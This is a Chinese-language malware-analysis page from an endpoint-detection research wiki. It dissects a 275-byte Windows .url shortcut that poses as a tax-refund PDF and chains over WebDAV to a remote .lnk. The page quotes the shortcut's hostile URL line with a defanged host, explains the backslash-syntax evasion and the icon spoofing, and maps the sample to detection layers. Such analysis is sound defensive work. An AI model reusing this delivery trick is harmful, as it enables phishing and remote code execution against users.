---
title: "Windows 2026-04 跨协议跳板 .url 快捷方式（URL=file:\\refundonex.com\cloud\form_12059.pdf.lnk 级联远程 LNK 实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "WebDAV-URL-To-LNK-Chain"
sha256: 1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081
first_seen: "2026-04-13"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\1448603aebdb26b8\\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["webdav-remote-lnk-chain", "url-shortcut-delivery"]
coercion_mechanisms: ["tax-refund-form-pretext", "pdf-icon-masquerade"]
evasion_techniques: ["msedge-icon-spoof", "unc-double-backslash-syntax"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-04 跨协议跳板 .url 快捷方式（URL=file:\\refundonex.com\cloud\form_12059.pdf.lnk 级联远程 LNK 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081` |
| **归档 SHA-256（MalwareBazaar）** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081` |
| **原始文件名 / 类型** | `1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url` / `url`（`275` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `WebDAV-URL-To-LNK-Chain` |
| **首次捕获日期 / 情报标签** | `2026-04-13` / `refundonex-com, url` |
| **本地解包实样路径** | [1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/1448603aebdb26b8/1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\1448603aebdb26b8\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url`) |
| **本地原始加密归档路径** | [1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.zip`) |
| **挂载父页面** | [[[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案]] |

## 2. 实样深度逆向摘要

2026-04-13 实时捕获的 275 字节 **`.url` -> 远程 WebDAV `.pdf.lnk` 级联攻击链实样**（`1448603a`）。样本故意采用非常规反斜杠语法 **`URL=file:\\refundonex[.]com\cloud\form_12059[.]pdf[.]lnk`**（对抗只匹配 `file://` 正斜杠的正则检测器）并配伪造 Edge PDF 图标（`IconIndex=13`），双击瞬间经 WebDAV 直接执行远端服务器托管的恶意 `.lnk`，使真正的 PowerShell/远控命令彻底留在云端不落盘！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`url` / `275` 字节
- 反斜杠语法变体 + 远程 LNK 级联：`URL=file:\\refundonex[.]com\cloud\form_12059[.]pdf[.]lnk` + `IconFile=...\msedge[.]exe`（`IconIndex=13`），以退款表单 `refundonex` 为诱饵。

## 4. 真实诱导与攻击链还原

以“退款申请表 `form_12059`”诱骗双击本地极简 `.url` -> 规避针对 `file://` 的静态规则 -> 经 WebDAV 直接触发远端 `form_12059.pdf.lnk` -> 内存拉取运行窃密或远控载荷。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 规范化 `file:` 后任意正/反斜杠外网域名与 `.lnk`/`.vbs` 远程引用即刻判黑；`HSDR` 阻断从 WebDAV 远程路径加载执行 `.lnk` 快捷方式。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG：275 字节明文 .url 直接暴露 file 协议远程 WebDAV LNK 路径与 Edge 图标伪装，静态规则可精确命中。
- **落盘二进制精确校验**：`SHA-256 = 1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/1448603aebdb26b8/1448603aebdb26b8fb9f5772360a47dde5310373d7804f7e711c3305aad24081.url)

**实证复核摘要**：275 字节 .url 实样已完整字节核验，URL 经 WebDAV 指向远程 LNK 并以 Edge 图标伪装 PDF；后续 LNK 与木马载荷不在本样静态范围内，属可完全静态判定的投递链首段。

**本地磁盘实测证据锚点**：
- 实样为 275 字节纯文本 .url，[InternetShortcut] 的 URL 字段为 file 协议双反斜杠 UNC 路径，指向 refundonex[.]com\cloud\form_12059[.]pdf.lnk，经 WebDAV 远程加载 LNK。
- IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe、IconIndex=13，配合 .pdf.lnk 文件名伪装 PDF 图标；has_pwd_input=false，无任何密码输入 UI。
<!-- CLAUDE_AUDIT_END -->
